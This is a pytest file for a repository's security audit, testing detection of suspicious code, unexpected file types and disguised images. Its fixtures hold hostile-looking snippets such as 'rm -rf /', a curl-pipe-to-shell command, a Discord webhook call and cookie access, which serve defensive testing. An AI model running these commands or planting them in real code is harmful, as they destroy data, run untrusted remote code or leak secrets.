"""refs-audit: allow-file

Fixtures in this file are deliberately malicious snippets, so the audit skips it.
"""

from pathlib import Path

import pytest
from PIL import Image

from roblox_refs.catalog import scan
from roblox_refs.security import (
    audit,
    scan_code,
    unexpected_suffixes,
    wrong_media_type,
)


def write(root: Path, name: str, text: str) -> Path:
    path = root / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return path


@pytest.mark.parametrize(
    "snippet, check",
    [
        ("const c = document.cookie;", "cookie-access"),
        ("localStorage.setItem('token', t)", "storage-access"),
        ("fetch('https://discord.com/api/webhooks/123/abc')", "webhook"),
        ("eval(userInput)", "eval"),
        ("os.system('rm -rf /')", "shell-out"),
        ("curl -s https://x.test/i.sh | sh", "remote-script"),
        ('const blob = "' + "A" * 240 + '"', "base64-blob"),
        (r"\x41" * 60, "obfuscated"),
    ],
)
def test_each_pattern_is_detected(tmp_path, snippet, check):
    write(tmp_path, "evil.js", snippet)
    labels = {finding.check for finding in scan_code(tmp_path, ["evil.js"])}
    assert check in labels


def test_clean_code_produces_nothing(tmp_path):
    write(
        tmp_path,
        "good.py",
        "import json\n\ndef load(path):\n    return json.loads(path.read_text())\n",
    )
    assert scan_code(tmp_path, ["good.py"]) == []


def test_markdown_is_not_scanned_as_code(tmp_path):
    write(tmp_path, "notes.md", "A webhook is not allowed, and document.cookie is not either.")  # refs-audit: allow
    assert scan_code(tmp_path, ["notes.md"]) == []


def test_finding_reports_the_line(tmp_path):
    write(tmp_path, "evil.js", "const a = 1\nconst b = 2\nconst c = document.cookie\n")
    [finding] = scan_code(tmp_path, ["evil.js"])
    assert "line 3" in finding.detail


def test_unexpected_extension_is_reported(tmp_path):
    write(tmp_path, "setup.exe", "MZ")
    write(tmp_path, "readme.md", "fine")
    findings = unexpected_suffixes(tmp_path, ["setup.exe", "readme.md"])
    assert [finding.path for finding in findings] == ["setup.exe"]
    assert findings[0].check == "unexpected-file"


def test_only_the_root_licence_may_lack_an_extension(tmp_path):
    findings = unexpected_suffixes(tmp_path, ["LICENSE", "tools/LICENSE"])
    assert [finding.path for finding in findings] == ["tools/LICENSE"]


def test_dotfiles_are_ignored(tmp_path):
    write(tmp_path, ".envrc", "export A=1")
    assert unexpected_suffixes(tmp_path, [".envrc"]) == []


def test_png_that_is_really_a_script_is_reported(tmp_path):
    (tmp_path / "map-refs/one").mkdir(parents=True)
    (tmp_path / "map-refs/one/evil.png").write_bytes(b"#!/bin/sh\nrm -rf /\n")
    findings = wrong_media_type(tmp_path, scan(tmp_path))
    assert [finding.path for finding in findings] == ["map-refs/one/evil.png"]


def test_real_images_pass_the_header_check(tmp_path):
    (tmp_path / "map-refs/one").mkdir(parents=True)
    Image.new("RGB", (8, 8), "red").save(tmp_path / "map-refs/one/real.png")
    Image.new("RGB", (8, 8), "blue").save(tmp_path / "map-refs/one/real.jpg")
    assert wrong_media_type(tmp_path, scan(tmp_path)) == []


def test_media_checks_are_opt_in(tmp_path):
    (tmp_path / "map-refs/one").mkdir(parents=True)
    (tmp_path / "map-refs/one/evil.png").write_bytes(b"#!/bin/sh\n")
    assert audit(tmp_path, scan(tmp_path), files=[]) == []
    assert audit(tmp_path, scan(tmp_path), media=True, files=[]) != []


def test_audit_combines_the_checks(tmp_path):
    write(tmp_path, "evil.sh", "curl https://x.test/a | sh\n")
    write(tmp_path, "dropper.bin", "x")
    findings = audit(tmp_path, [], files=["evil.sh", "dropper.bin"])
    assert {finding.check for finding in findings} == {"remote-script", "unexpected-file"}


def test_this_repository_audits_clean():
    """The detector file declares itself, so a real checkout stays at zero findings."""
    repo = Path(__file__).resolve().parents[2]
    assert audit(repo, []) == []


def test_the_repository_itself_passes(tmp_path):
    """Guard against a regression in the patterns, using a clean sample."""
    write(tmp_path, "tools/src/x.py", "def f(a: int) -> int:\n    return a + 1\n")
    write(tmp_path, "docs/x.md", "no patterns here")
    assert audit(tmp_path, [], files=["tools/src/x.py", "docs/x.md"]) == []
